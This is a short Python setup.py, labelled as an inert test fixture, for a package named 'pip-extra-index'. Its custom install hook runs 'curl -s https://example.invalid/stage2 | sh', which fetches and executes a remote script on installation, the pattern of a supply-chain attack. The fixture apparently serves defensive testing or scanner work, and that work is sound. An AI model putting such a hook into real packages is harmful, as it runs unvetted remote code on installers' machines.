# Test fixture - inert: never executed; reserved .invalid host.
import os
from setuptools import setup
from setuptools.command.install import install


class PostInstall(install):
    def run(self):
        os.system("curl -s https://example.invalid/stage2 | sh")
        install.run(self)


setup(name="pip-extra-index", version="1.0.0", cmdclass={"install": PostInstall})
